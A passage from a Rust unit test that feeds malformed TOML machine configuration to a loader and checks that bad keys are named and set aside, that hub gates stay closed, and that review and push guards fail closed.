    std::fs::write(&config, "[machine]\nname = \"devbox\"\n[disk]\nusable = \"lots\"\ntrim_below = \"40 GB\"\n[builds]\nslots = 999\n[hub]\ncommands = \"all\"\n[[routines]]\nid = \"x\"\ntitle = \"X\"\nprompt = \"p\"\nevery = \"1h\"\n[[routines]]\nid = \"y\"\ntitle = \"Y\"\nprompt = \"p\"\nevery = \"1h\"\n").unwrap();
    assert!(check_machine(&config).is_err(), "doctor still fails on the file");
    let (machine, set_aside) = load_machine_setting_aside(&config).unwrap();
    assert_eq!(machine.machine_name.as_deref(), Some("devbox"));
    assert_eq!((machine.disk.usable, machine.disk.trim_below, machine.builds.slots), (None, Some(crate::disk::Limit::Gb(40)), None), "the keys beside the wrong ones are kept");
    for key in ["disk.usable:", "builds.slots:", "routines[0]", "routines[1]"] {
        assert!(set_aside.iter().any(|line| line.contains(key)), "{key} is named, by its place in the file: {set_aside:?}");
    }
    assert_eq!(set_aside.len(), 5, "hub.commands, and each routine as a whole: {set_aside:?}");
    let (gates, why) = hub_gates_in(&config);
    assert!(gates == CLOSED_GATES && why.is_some_and(|why| why.contains("disk.usable")), "a key set aside keeps the hub's gates closed, as a file that does not parse does");
    std::fs::write(&config, "[disk\nusable = 1\n").unwrap();
    assert!(load_machine(&config).is_err(), "a file that is no TOML names no key to set aside");
    for guard in ["[review]\nauto = \"sometimes\"\n", "[task]\nrequire_accept = \"yes\"\n"] {
        std::fs::write(&config, guard).unwrap();
        assert!(load_machine(&config).is_err(), "a key that holds back a push or a review fails closed: {guard}");
    }
}
